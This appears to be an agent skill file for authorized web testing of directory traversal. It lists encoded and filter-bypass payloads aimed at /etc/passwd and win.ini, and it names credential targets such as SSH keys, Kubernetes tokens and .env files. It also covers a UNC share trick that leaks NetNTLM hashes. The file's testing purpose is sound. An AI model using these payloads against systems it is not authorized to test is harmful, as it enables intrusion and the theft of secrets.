---
name: directory-traversal
description: "Path/directory traversal testing. Use when a param names a file/path (download, template, lang, image) and you want to read files outside the intended dir."
metadata:
  user-invocable: "true"
---

# Directory Traversal

## Shortcut
On any file-referencing param, try `../../../../etc/passwd` (Linux) / `..\..\..\windows\win.ini` (Windows). If `../` is stripped, escalate encodings: `%2e%2e%2f`, double-encode `%252e%252e%252f`, mangled `....//`, or `..;/` (Tomcat behind a proxy). Old servers only: `%c0%ae`, `%00`. Confirm with a known file's contents.

## Detection
- **curl removes `../` from a path before it sends it: use `--path-as-is`.** Without it the test never left your machine. In a query string it stays.
- First a file next to the normal one: `x/../NORMAL.pdf` gives the same file = the path is resolved. Too many `../` do no harm.
- `/etc/passwd` returns `root:x:0:0:` / `win.ini` returns `[fonts]` = traversal confirmed.
- Use `/etc/hostname` or `C:\windows\win.ini` as low-sensitivity proof files.

## Payloads
Core + encodings:
```
../../../../etc/passwd                    ..\..\..\windows\win.ini
%2e%2e%2f%2e%2e%2fetc%2fpasswd            # url-encoded
%252e%252e%252fetc%252fpasswd             # double (Spring CVE-2018-1271)
%c0%ae%c0%ae/%c0%ae%c0%ae/etc/passwd      # overlong UTF-8
..%u2215..%u2215etc%u2215passwd           # unicode (Openfire CVE-2023-32315)
```
Filter bypass:
```
....//....//etc/passwd        # strip-once
/..;/..;/..;/                 # Nginx dir vs Tomcat /../
../../../etc/passwd%00.png     # cuts the ending off: PHP before 5.3.4, old Java
```

## Bypasses
- Absolute-path accepted: just `/etc/passwd`. Base prefix required: `/var/www/images/../../../etc/passwd`.
- "Must start with allowed dir": `images/../../../../etc/passwd`. Ending forced: take a file that has it, or a path that keeps the suffix.
- WAF strips sequences recursively -> `....//`; once-only -> nested `..././`.

## Escalation & Impact
- Lab only, or named in the report as what would be possible: source, `.env`, DB configs, `/home/*/.ssh/id_rsa`, cloud/K8s tokens (`/run/secrets/kubernetes.io/serviceaccount/token`), `/proc/self/environ`.
- Windows UNC (`\\attacker\share\x`) can leak NetNTLM for cracking/relay. If the param feeds `include()`, this becomes LFI->RCE (see file-inclusion).

## Proof
- The content of one harmless file (`/etc/hostname`, `win.ini`, the first line of `/etc/passwd`). No keys, no tokens, no customer files.

## Do not report
- A 200 with the normal page or an error. Compare with a file that doesn't exist.
- `../` that stays inside the folder, or reaches only files that are public anyway.

## Tools
- [dotdotpwn](https://github.com/wireghoul/dotdotpwn), ffuf with a traversal wordlist, Burp Intruder; [windowsblindread](https://github.com/soffensive/windowsblindread) file list.

## References
- https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Directory%20Traversal
- https://portswigger.net/web-security/file-path-traversal

## Also: ASP.NET
- /(S(x))/admin/ and /app/(S(x))/pro/(S(x))tected/x.aspx: the server drops the (S(...)) parts, a filter in front doesn't (CVE-2023-36899, CVE-2023-36560).
